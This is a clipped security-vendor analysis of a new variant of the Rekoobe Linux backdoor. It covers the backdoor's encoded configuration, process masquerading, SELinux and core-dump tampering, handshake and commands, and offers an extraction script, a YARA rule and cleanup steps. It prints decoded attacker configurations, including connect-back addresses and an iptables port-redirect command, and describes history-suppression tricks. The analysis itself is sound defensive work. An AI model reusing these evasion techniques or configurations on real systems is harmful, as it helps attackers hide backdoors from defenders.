---
title: A new Rekoobe variant seen in the wild
source: https://securelist.com/new-rekoobe-variant-linux-backdoor/122374/
source_host: securelist.com
clip_date: 2026-12-18T20:18:01+08:00
trace_id: 8faf4ca5-125a-403e-9f9d-f53e706894b2
content_hash: a67eb4f26e891a2a982f442cbf5c695c6e5afd9504d518e610e30056916a43eb
status: synced
tags:
  - Linux安全
  - 恶意样本
series: null
feed_source: Kaspersky Securelist
ai_summary: 经过 XOR 解码的 0x200 字节配置、参数伪造和 SELinux 上下文改写，使这个 Rekoobe 新变种在 Linux 上仅凭进程名和端口几乎无法识别。
ai_summary_style: key-points
images_status:
  total: 31
  succeeded: 31
  failed_urls: []
notion_page_id: 43a75244-d011-816d-bd59-f7e393b94795
ioc:
  cves: []
  cwes: []
  hashes:
    - 120003feb248a00cf323b661786aa587
    - 2e10ed8b541a705934f4c70e18b2a840
    - 629cf77e0f29841d2e2ef9d093e8ec30
    - 6e1e4094c9ac41f589625f590f3f2d1b
    - a23e0bbca9fbbdf7ef89e2601138cfea
    - b6101b08f4014c30b18ae99d7ecff542
    - bbb7236bbf57c2ccfab767fe1107fe15
  domains: []
  tools: []
  techniques: []
---

> 💡 **AI 总结（key-points）**
>
> 经过 XOR 解码的 0x200 字节配置、参数伪造和 SELinux 上下文改写，使这个 Rekoobe 新变种在 Linux 上仅凭进程名和端口几乎无法识别。
> 
> - **配置解码：** 在二进制中，两个 `0x55aa` 标记之间夹着 0x200 字节数据；程序用固定密钥 `0xAA` 逐字节异或，解出的内容是一条完整命令行（进程名、`-l tcp:0.0.0.0:端口:密钥`）；设置环境变量 `O` 时，只打印配置后退出。
> - **参数伪造：** 首次运行通过 `setenv("__")` 和 `execvp` 重启自身，重启后把该变量清零，使进程列表只剩伪装名（如 `iscsistatd`），没有参数和工作目录痕迹。
> - **反取证：** 先调用 `setrlimit(RLIMIT_CORE, 0)` 关闭核心转储，再写 `/proc/self/attr/current`，将 SELinux 上下文换成 unconfined；随后调用 `fork` 和 `setsid` 转入后台，并关闭 0–1023 号文件描述符。
> - **隐蔽驻留：** 仅当以 root 运行且内核版本不是 2.4 时，才在 `/usr/share/<随机名>` 上 `unshare(CLONE_NEWNS)` 后挂载 256MB tmpfs，并用抽象命名空间 AF_UNIX 套接字 `/var/run/<名>.lck` 保证单实例。
> - **通信与命令：** 用 HMAC-SHA1 派生 AES-128 密钥；首包须匹配常量 `d0 43 d3 52…`，回显后才继续，所以扫描端口无 banner；命令 3–12 含系统信息、上传下载、pivot 转发、原始套接字抓包注入、`openpty` 交互 shell（带 `HISTFILE=/dev/null`）。

![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/c4af1fd977a238f0.jpg)

## Introduction

During a recent incident response engagement, we at Kaspersky GERT spotted an interesting ELF (Executable and Linkable Format) artifact on a Linux system. Our analysis indicates that this malware is a new variant of Rekoobe, a Linux malware family based on the open-source backdoor Tiny SHell. The artifact waits for an attacker to connect on a port specified in its static configuration, allowing them to interact with the system via a shell, and to upload files to and download files from the compromised machine.

Although the code base is well-known, the analyzed samples, including the ones discovered in public threat feeds, bring several additions that make them harder to find on a running system, including an XOR-encoded configuration, process argument spoofing, and functionality to disable core dumps and change their SELinux context (SELinux is a mandatory access control security module for Linux).

In this article, we analyze this artifact and describe its capabilities. Finally, we provide guidance on how to detect this threat in your infrastructure.

## Triage

Our analysis began by inspecting the hashes and characteristics of the artifact. As shown in the figure below, the artifact is an ELF 64-bit binary.

[![File hashes and identification](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/b6e055615fdeaf93.png "new-rekoobe-variant-linux-backdoorEN1")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/17155542/new-rekoobe-variant-linux-backdoorEN1.png)

File hashes and identification

The file has moderate entropy across regions, meaning it is likely not packed with any common packer, such as UPX:

[![Entropy analysis](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/968a810efef9e7ef.png "new-rekoobe-variant-linux-backdoorEN2")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/17155605/new-rekoobe-variant-linux-backdoorEN2.png)

Entropy analysis

The ELF header analysis shows that the entry point address of the program is located at the virtual address `0x402110`. The type EXEC shows that the binary is always loaded at the same address, and the number of section headers is 0, meaning that the section table was removed, probably to make disassembly harder.

The string analysis of the artifact reveals interesting patterns, including format strings, paths that indicate modifications of the process, command-line options, socket usage, and usage of a temporary file system:

[![Interesting strings](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/4997d8258e2b19eb.png "new-rekoobe-variant-linux-backdoorEN4")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/17155712/new-rekoobe-variant-linux-backdoorEN4.png)

Interesting strings

Below is a list of some of the strings mentioned:

-   15ecf %u.%u.%u.%u
-   **15ee3 /proc/self/exe**
-   **15f00 /usr/share/\***
-   15f0d %s/%s
-   15f13 unknown
-   15f1b %s %s %s %s %s
-   15f31 %-16s %-18s %-18s %-18s
-   15f62 cd %s
-   15f69 break
-   **15f79 /var/run/%s.lck**
-   15f90 %-16s %-18s %-18s %-18s 0x%-4x
-   15fb0 %41s %41s %41s %\*s %\*s %\*s %\*s %41s %\*s %\*s %\*s
-   **15fe0 s:l:c:d:D:1e:E:X:TUSm:k:K:W:n:N:u:x:f:vV**
-   162be size=%um
-   **162c7 tmpfs**

Capability analysis shows that the artifact contains suspicious characteristics (e.g., obfuscated stackstrings) and is able to perform critical operations, such as reading and sending data from a client to a server, executing shell commands received from a socket, reading files, and encrypting data.

[![Malware capabilities](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/b95a8957d0dcc4c1.png "new-rekoobe-variant-linux-backdoorEN5")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/17155747/new-rekoobe-variant-linux-backdoorEN5.png)

Malware capabilities

## Command-line options

To understand the program’s behavior, we proceeded with static analysis and reverse engineering. The first step was to confirm the main function of the program:

[![Entry point and main function](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/c29cea1d39f3b35a.png "new-rekoobe-variant-linux-backdoorEN6")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/17155834/new-rekoobe-variant-linux-backdoorEN6.png)

Entry point and main function

Inside the main function, the artifact calls `getopt()` to parse the accepted options, which are contained in one of the strings we described earlier.

[![Call to getopt and the switch statement](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/865ba2c73b7bce1b.png "new-rekoobe-variant-linux-backdoorEN7")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/17155925/new-rekoobe-variant-linux-backdoorEN7.png)

Call to getopt and the switch statement

The switch statement that follows the `getopt()` call handles each option. In total, the artifact accepts 23 command-line options, summarized in the table below.

| **Option** | **Description** | **Default value** |
| --- | --- | --- |
| \-l | Listening mode. The following format is used: protocol:address:port:secret |     |
| \-c | Connect-back mode, in which the artifact connects to the attacker (reverse shell) |     |
| \-f | Relay mode |     |
| \-T, -U, -S | Use TCP, UDP, or SCTP | TCP |
| \-s | Secret used to protect the communication |     |
| \-x | Replace AES with a single-byte XOR with the given key | AES |
| \-m | Maximum size of a message | 1500 |
| \-k | Keep-alive interval | 60 seconds |
| \-W | Timeout for network operations | 10 minutes |
| \-K | Idle timeout for shell and relay sessions | 120 minutes |
| \-d | Delay between connection attempts | 600 seconds |
| \-D | Time before resolving the host name again | 24 hours |
| \-1 | Connect once and exit |     |
| \-n | Directory used for the hidden tmpfs | /usr/share/<random> |
| \-N | Size of the tmpfs | 256 MB |
| \-u | Name of the lock socket | /var/run/<name>.lck |
| \-X | Command executed at startup |     |
| \-e | Command executed before each connection |     |
| \-E | Command executed at the beginning of each cycle and on exit |     |
| \-v | Accepted by the parser, but not implemented |     |
| \-V | Print the version and exit |     |

## Embedded configuration

Before parsing the options, the program executes a function (`FUN_004099b0`) that receives a pointer to a data region in the binary:

[![Data pointer passed to FUN\_004099b0](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/9ced07dc43145ae4.png "new-rekoobe-variant-linux-backdoorEN8")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/17160024/new-rekoobe-variant-linux-backdoorEN8.png)

Data pointer passed to FUN_004099b0

By inspecting this region in the artifact, we can see that it contains a block of data between two `0x55aa` markers. This technique is typically used by malware that attempts to decode data for use at runtime. The repetition of some byte values (e.g., `0xd9` and `0x9a`) suggests that the malware uses a simple encoding scheme.

[![Encoded data between the 0x55AA markers](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/bfb5229bba994b71.png "new-rekoobe-variant-linux-backdoorEN9")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/17160112/new-rekoobe-variant-linux-backdoorEN9.png)

Encoded data between the 0x55AA markers

By following the execution of `FUN_004099b0`, we reach a call to `FUN_00409610`, passing `0x200` bytes as an argument, which corresponds to the size of the previously mentioned marked region:

[![Call to the decoding function](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/3bf528739225d005.png "new-rekoobe-variant-linux-backdoorEN10")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/17160149/new-rekoobe-variant-linux-backdoorEN10.png)

Call to the decoding function

This function decodes the block using XOR with the fixed value of `0xAA`.

[![XOR decoding routine](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/f8bb24d5b0ad27d2.png "new-rekoobe-variant-linux-backdoorEN11")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/17160607/new-rekoobe-variant-linux-backdoorEN11.png)

XOR decoding routine

With the key, we were able to decode the entire block:

```
iscsistatd -l tcp:0.0.0.0:35895:2e10ed8b541a705934f4c70e18b2a840
```

The decoded data is a complete command line. The first word (`iscsistatd`) is the name that the process will use. The `-l` option puts the artifact in listening mode with the following configuration:

-   `tcp`: the protocol to use
-   `0.0.0`: the address to listen on (all interfaces)
-   `35895`: the port to use
-   `2e10ed8b541a705934f4c70e18b2a840`: the secret used to protect the communication

Since there is no remote address in the configuration, the attacker needs to connect to the compromised machine.

We can also confirm the decoding via dynamic analysis using gdb (GNU Debugger). In the figure below, we inspect the bytes in memory before and after the decoding routine:

[![Decoded bytes in dynamic analysis](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/2a7381ad14e6d441.png "new-rekoobe-variant-linux-backdoorEN12")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/17160650/new-rekoobe-variant-linux-backdoorEN12.png)

Decoded bytes in dynamic analysis

Interestingly, the function `FUN_004099b0` contains a procedure to identify an environment variable named “O”, whose value starts with “O”. If these two conditions are met, the artifact only prints the decoded command line and exits (probably used for debugging purposes):

[![Check for the ](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/ca50a828f5b019e8.png "new-rekoobe-variant-linux-backdoorEN13")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/17160745/new-rekoobe-variant-linux-backdoorEN13.png)

Check for the “O” environment variable

[![Configuration printed by the artifact](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/63e5878ae5cd3bd2.png "new-rekoobe-variant-linux-backdoorEN14")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/17160807/new-rekoobe-variant-linux-backdoorEN14.png)

Configuration printed by the artifact

## Process masquerading

The artifact then checks whether the environment variable `__` is set. On the first execution, the variable is absent: the malware decodes the 0x200-byte block with `FUN_00409610`, as described above, and calls a helper (`FUN_004098ac`). The helper calls the `setenv("__", text)` function, truncates the text at the first space, resolves `/proc/self/exe` with `readlink()`, and calls the `execvp()` function on that path with the truncated text as the only argument:

[![Re-execution with a different process name](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/30f5268e9290c13e.png "new-rekoobe-variant-linux-backdoorEN15")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/17160839/new-rekoobe-variant-linux-backdoorEN15.png)

Re-execution with a different process name

In the re-executed process, the variable is present. In this case, the artifact uses its content as the command line and overwrites it with zeros, so the configuration is cleared from the process environment. The result is a process named `iscsistatd`, with no additional parameters or signs of execution from a specific working directory. This technique is called argument spoofing.

[![Process listing showing only the fake name](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/a14ca23f167ce5f1.png "new-rekoobe-variant-linux-backdoorEN16")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/17161127/new-rekoobe-variant-linux-backdoorEN16.png)

Process listing showing only the fake name

## Core dumps and SELinux tampering

Before accessing the configuration, the artifact calls `FUN_00408298` and `FUN_00407f01`, responsible for disabling core dumps and changing the SELinux context, respectively.

[![Calls to FUN\_00408298 and FUN\_00407f01](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/9ec49a834a31d449.png "new-rekoobe-variant-linux-backdoorEN17")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/17161324/new-rekoobe-variant-linux-backdoorEN17.png)

Calls to FUN_00408298 and FUN_00407f01

As shown in the figures below, the first function calls `getrlimit()` for `RLIMIT_CORE`, then sets its value to 0 with `setrlimit()`, effectively disabling the generation of core dumps that could be useful in revealing the artifact’s behavior.

[![Core dumps disabled with setrlimit()](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/28a76a580ca1ad49.png "new-rekoobe-variant-linux-backdoorEN18")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/17161347/new-rekoobe-variant-linux-backdoorEN18.png)

Core dumps disabled with setrlimit()

After that, the malware checks whether `/sys/fs/selinux/enforce` or `/selinux/enforce` is present via `FUN_00407f01`. If so, it opens `/proc/self/attr/current`, which contains the security context of the process, and writes the first of two unconfined context strings; if the write fails, it tries the second. Writing to that file asks the kernel to change the calling process’s SELinux context. If the kernel accepts the request, the process runs in an unconfined domain, where SELinux applies almost no restrictions to it.

[![SELinux context change](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/9231fd46472eeb4b.png "new-rekoobe-variant-linux-backdoorEN19")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/17161407/new-rekoobe-variant-linux-backdoorEN19.png)

SELinux context change

## Daemonization and hidden tmpfs

After the initial setup and argument handling, a `fork()` system call is made; the parent process exits and the child process calls `setsid()` and `chdir("/")`. It then closes file descriptors 0 to 1023. This is done to daemonize the process and prevent terminal output and hangs.

[![Daemonization](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/27d7b9d7b6b6ea59.png "new-rekoobe-variant-linux-backdoorEN20")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/17161612/new-rekoobe-variant-linux-backdoorEN20.png)

Daemonization

Immediately after closing the file descriptors, the malware calls `FUN_00409e8d`. This function continues only when the artifact is running as root and the kernel version does not start with 2.4. It selects a random directory inside `/usr/share` and creates a helper thread (`FUN_0040a052`), which calls `FUN_00410b00`. As shown in the figure below, this function calls `unshare(CLONE_NEWNS)` through `syscall()` (number `0x110`), changes the mount propagation of `/` with the flags `MS_REC` and `MS_SLAVE` (`0x84000`), and mounts a tmpfs over the selected directory. The default size is 256 MB.

[![unshare() and mount() calls](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/6bc42954a857ac2e.png "new-rekoobe-variant-linux-backdoorEN21")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/17161648/new-rekoobe-variant-linux-backdoorEN21.png)

unshare() and mount() calls

The main function then formats the string `/var/run/%s.lck` with the program’s own name and passes it to `FUN_0040fcb7`.

[![Lock socket formatting and creation](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/ef5de2f4b11a118a.png "new-rekoobe-variant-linux-backdoorEN22")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/17161709/new-rekoobe-variant-linux-backdoorEN22.png)

Lock socket formatting and creation

This function calls the `socket()` system call to create an `AF_UNIX` socket, followed by `bind()` and `listen()`. The socket is created in the abstract namespace, so no file is left on disk. Since only one process can bind to this name, the artifact uses it as a lock to guarantee a single running instance.

[![Creation of the AF\_UNIX socket](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/006f3665958aa5f2.png "new-rekoobe-variant-linux-backdoorEN23")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/17161844/new-rekoobe-variant-linux-backdoorEN23.png)

Creation of the AF_UNIX socket

## Network communication

The malware then calls `bind()` and `listen()` using the address and port specified in the configuration (`0.0.0.0:35895`). For each connection returned by `accept()`, the artifact calls `fork()` and the new process executes the connection handler (`FUN_0040e311`). This function calls `fork()` again and the intermediate process exits.

[![Listening socket and connection handling](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/c0b2532304b920ca.png "new-rekoobe-variant-linux-backdoorEN24")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/17161936/new-rekoobe-variant-linux-backdoorEN24.png)

Listening socket and connection handling

The connection handler function (`FUN_0040e311`) performs multiple operations, including key derivation for establishing an encrypted connection with the attacker. As shown in the capability analysis, the artifact uses AES and SHA-1. The key derivation is done by `FUN_00402770` as shown below. It calculates the SHA-1 hash of the secret found in the configuration concatenated with a 20-byte salt that changes with every message. The first 128 bits of the result are used as the AES key, and the constants `0x36` and `0x5c` are the inner and outer pads of an HMAC.

[![Key derivation](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/99521c67b70b2454.png "new-rekoobe-variant-linux-backdoorEN25")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/17162104/new-rekoobe-variant-linux-backdoorEN25.png)

Key derivation

The first message of a session is validated by `FUN_00403205`. The artifact receives one message and compares its 16 bytes with a constant stored in the data segment at `0x6185d0`: `d0 43 d3 52 56 39 09 1b 40 6f 8f 6c 23 ea 77 05`. If they match, it sends the same constant back to the attacker; otherwise the connection is closed. This is a clever approach: since [banner grabbing](https://en.wikipedia.org/wiki/Banner_grabbing) or service detection on the malware’s listening port returns no results, because the artifact never sends data first and only answers a first message protected with the secret.

[![Handshake validation](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/5c28802421c79927.png "new-rekoobe-variant-linux-backdoorEN26")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/17162211/new-rekoobe-variant-linux-backdoorEN26.png)

Handshake validation

The attacker must initiate communication; the malicious artifact stays in a listening state waiting for connections on the specified port. The figure below shows the main system calls performed during the initialization of the malware up to the listening state:

[![Malware's syscalls](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/b159267426ee15c5.png "new-rekoobe-variant-linux-backdoorEN27")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/17162237/new-rekoobe-variant-linux-backdoorEN27.png)

Malware’s syscalls

## Supported commands

After the handshake, the connection handler enters a loop that receives one byte and uses it as a command. To locate this code, we followed the references to `openpty()` until `FUN_0040d1ed`, which is called only inside a switch statement of `FUN_0040e311`. In the decompiled code, the switch uses the received byte minus 3, so case 0 corresponds to command 3. The screenshot and the table below show the cases and the commands supported by the artifact, respectively:

[![Command switch](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/668d8431885cff84.png "new-rekoobe-variant-linux-backdoorEN28")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/17162344/new-rekoobe-variant-linux-backdoorEN28.png)

Command switch

| **Command** | **Function** | **Description** |
| --- | --- | --- |
| 3, 4 | FUN_0040a1f5 | Collects information about the system (kernel version, network interfaces, routing table, process IDs, and the version of the artifact) |
| 5   | Inside the handler | Sends SIGUSR1 (user-defined signal) to a process. It is only useful in connect-back mode |
| 6   | Inside the handler | Returns the received data (connection test) |
| 7   | FUN_0040b1b5 | Sends a file from the machine to the attacker |
| 8   | FUN_0040b746 | Receives a file from the attacker, setting its permissions and timestamps with chmod() and utime() |
| 9   | FUN_0040aca6 | Connects to another host and relays the traffic (pivoting) |
| 10  | FUN_0040bd4a | Opens a raw socket (AF_PACKET) on a network interface, with optional promiscuous mode, to capture and inject packets |
| 11  | FUN_0040d1ed | Executes a shell or a single command |
| 12  | Inside the handler | Ends the session |

The function `FUN_0040d1ed` (command 11, which is case 8, since 11 − 3 = 8) is responsible for the shell. It creates a pseudo-terminal with `openpty()`. If the command is empty, an interactive bash shell is executed with the options `--noprofile` and `--norc`; otherwise the command is executed with `/bin/sh -c`. When `/bin/sh` is not available, `/bin/busybox` is used instead.

[![Shell execution](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/212910ac54cd074c.png "new-rekoobe-variant-linux-backdoorEN29")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/17162620/new-rekoobe-variant-linux-backdoorEN29.png)

Shell execution

Before executing the shell, the function builds a new set of environment variables. Among them are `HISTFILE=/dev/null` and an empty `PROMPT_COMMAND`, which prevent commands from being logged.

[![Environment variables built on the stack](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/127563ebdbb24a59.png "new-rekoobe-variant-linux-backdoorEN30")](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/17162642/new-rekoobe-variant-linux-backdoorEN30.png)

Environment variables built on the stack

## Similar samples and configuration extraction

We found various samples in the wild with similar configurations. We developed the following Python script to identify and extract their configurations. It enables defenders to inspect suspicious files related to this Rekoobe variant and identify the target process it tries to mimic. Please note that variants found after the publication of this article may require further modifications for the script to work.

```python
#!/usr/bin/env python3
import re
import sys

data = open(sys.argv[1], "rb").read()
found = False

for m in re.finditer(rb"\x55\xaa(?=[^\x00])", data):
    blob = data[m.end():m.end() + 0x200]
    if data[m.end() + 0x200:m.end() + 0x202] != b"\x55\xaa":
        continue

    enc = blob.split(b"\x00", 1)[0]
    cfg = bytes(b ^ 0xAA for b in enc)

    if not cfg or not all(32 <= c < 127 for c in cfg):
        continue

    found = True
    text = cfg.decode()
    print(f"offset   : 0x{m.start():x}")
    print(f"cmdline  : {text}")

if not found:
    print("no embedded config found")
```

The following configurations were identified. Since each sample uses a unique configuration, hunting for these names alone is not a comprehensive approach:

-   dmisp -p 443 -s 6e1e4094c9ac41f589625f590f3f2d1b -t 194.233.171.63 -d 1140
-   rpcbin -l tcp:0.0.0.0:8958:120003feb248a00cf323b661786aa587
-   iscsistatd -l tcp:0.0.0.0:35895:2e10ed8b541a705934f4c70e18b2a840
-   picl -p 4040 -s a23e0bbca9fbbdf7ef89e2601138cfea
-   /sbin/auditd -s D2jM4jKzZztE -l 49413 -X 'sleep 120; /sbin/iptables -t nat -I PREROUTING 1 -p tcp --sport 1007:1010 -j REDIRECT --to-port 49413; /sbin/iptables -I INPUT_imunify360 1 -p tcp --sport 1007:1010 --dport 49413 -j ACCEPT'
-   nscd -c tcp:172.105.131.142:443:629cf77e0f29841d2e2ef9d093e8ec30 -d 938 -u /usr/sbin/nscd.lock
-   rpcbind -c tcp:95.179.148.90:443:b6101b08f4014c30b18ae99d7ecff542 -d 600
-   nsc -p 7110 -s bbb7236bbf57c2ccfab767fe1107fe15

## Detecting and terminating Rekoobe in your environment

We developed the following YARA rule for detecting this Rekoobe variant in Linux systems. The rule relies on cleartext strings and hexadecimal patterns. In addition, it was designed to identify both files on disk and running processes.

```swift
rule Rekoobe_Variant {
  meta:
    description = "Tiny SHell-derived Linux backdoor"
    author = "Kaspersky Global Emergency Response Team (GERT)"
  strings:
    $opt = "s:l:c:d:D:1e:E:X:TUSm:k:K:W:n:N:u:x:f:vV" ascii
    $fmt1 = "%64[^:]:%64[^:]:%u:%64[^:]:%u:%128[^:]" ascii
    $fmt2 = "%41s %41s %41s %*s %*s %*s %*s %41s %*s %*s %*s" ascii
    $lck = "/var/run/%s.lck" ascii
    $se1 = "system_u:system_r:unconfined_service_t:s0-s0:c0.c1023" ascii
    $se2 = "/proc/self/attr/current" ascii
    $glob = "/usr/share/*" ascii

    // constant used in the auth handshake
    $chal = { D0 43 D3 52 56 39 09 1B 40 6F 8F 6C 23 EA 77 05 }

    // unshare(CLONE_NEWNS) --> mov esi,0x20000 ; mov edi,0x110 ; mov eax,0 ; call syscall
    $unsh = { BE 00 00 02 00 BF 10 01 00 00 B8 00 00 00 00 E8 }

    // config decoder --> xor eax,0xFFFFFFAA ; mov [rdi],al
    $xor = { 83 F0 AA 88 07 }
  condition:
    (
      // file on disk
      uint32(0) == 0x464C457F and filesize < 500KB and
      ( $opt or $chal or ( 4 of ($fmt*, $lck, $se*, $glob) and ( $unsh or $xor ) ) )
    ) or (
      // running process
      not defined filesize and
      $opt in (0x400000..0x600000) and
      ( $chal in (0x600000..0x800000) or $unsh in (0x400000..0x600000) or $xor in (0x400000..0x600000) )
    )
}
```

The rule can be used to hunt for the artifact across the infrastructure by scanning all running processes:

```bash
# for pid in $(ps -e -o pid=); do yara -s <rule.yar> "$pid" 2>/dev/null; done
```

Once a process is identified, the commands below show its information, the original malware file, and the listening port. From a DFIR perspective, consider saving a copy of `/proc/<PID>/exe` for later malware analysis before killing the process. Preferably, compress the copy into an archive protected with the password “ *infected* “. Use the `kill` command to terminate the main process and any associated processes identified by the YARA rule:

```cpp
# ps aux | grep -i <process_name or PID>
# ls -l /proc/<PID>/exe
# netstat -nlp | grep -i <process_name>
# kill -9 <PID>
```

Since the artifact has no persistence of its own, we also recommend checking additional files modified by the threat actor to maintain persistence, and performing incident response to identify the full scope of the compromise. These include:

-   `/etc/crontab`, `/etc/cron.d/` and `/var/spool/cron/`
-   systemd unit files (`/etc/systemd/system/`, `/usr/lib/systemd/system`, `~/.config/systemd/user/`)
-   RC scripts (`/etc/rc.local`, `/etc/rc.d/`, `/etc/rc.local.d/`, `/etc/init.d/`)

## Victimology and attribution

Based on the characteristics of the identified artifacts, they appear to be variants of the open-source Tiny SHell backdoor and the Rekoobe malware. Rekoobe supports reverse shell and bind shell modes, file uploads and downloads, as well as command execution. It also protects C2 communication using authentication and encryption routines such as HMAC-SHA1 and AES-128, with configurations often XOR-encoded.

Another characteristic of Rekoobe is disguising itself as a legitimate process. Previous versions were reported to use `/bin/bash` and were also deployed alongside the Syslogk Linux kernel rootkit. Rekoobe malware has also been linked to intrusions into servers and to espionage campaigns.

Using public threat intelligence, we were able to identify detections of this malware in the countries shown in the chart below.

*Share of Rekoobe and Tiny SHell samples by country, 2025–2026 ([download](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2026/12/17163149/new-rekoobe-variant-linux-backdoorEN31.png))*

Rekoobe is known to be used by APT31. However, since it is derived from open-source software, other threat actors may also use it during their attacks.

## Conclusion

The analyzed samples show that a small and well-known code base can still be turned into a stealthy tool. The artifact does not exploit anything by itself, but it hides its configuration, its process name and arguments, and its working directory, and it responds only to someone who knows the secret. For defenders, this means that looking at process names or open ports alone is not enough. Scanning the memory of running processes with the YARA rule provided above, extracting the configuration of any sample found, and investigating how the artifact was started are the most effective ways to identify this threat.

Kaspersky products detect Rekoobe and its variants with the following verdicts: `HEUR:Backdoor.Linux.Rekoobe.gen`, `HEUR:Backdoor.Linux.TinyShell.a` and `HEUR:Trojan.Linux.Agent.gen`.

## MITRE ATT&CK mapping

The table below presents the MITRE ATT&CK TTPs identified for this malware.

|     |     |     |
| --- | --- | --- |
| **Tactic** | **Technique** | **Technique ID** |
| Execution | Command and Scripting Interpreter: Unix Shell | [T1059.004](https://attack.mitre.org/techniques/T1059/004/) |
| Stealth | Masquerading: Overwrite Process Arguments | [T1036.011](https://attack.mitre.org/techniques/T1036/011/) |
| Stealth | Hide Artifacts: Ignore Process Interrupts | [T1564.011](https://attack.mitre.org/techniques/T1564/011/) |
| Stealth | Obfuscated Files or Information: Encrypted/Encoded File | [T1027.013](https://attack.mitre.org/techniques/T1027/013/) |
| Stealth | Deobfuscate/Decode Files or Information | [T1140](https://attack.mitre.org/techniques/T1140/) |
| Defense Impairment | Disable or Modify Tools | [T1685](https://attack.mitre.org/techniques/T1685/) |
| Defense Impairment | Prevent Command History Logging | [T1690](https://attack.mitre.org/techniques/T1690/) |
| Command and Control | Encrypted Channel: Symmetric Cryptography | [T1573.001](https://attack.mitre.org/techniques/T1573/001/) |
| Command and Control | Non-Standard Port | [T1571](https://attack.mitre.org/techniques/T1571/) |
| Exfiltration | Exfiltration Over C2 Channel | [T1041](https://attack.mitre.org/techniques/T1041/) |
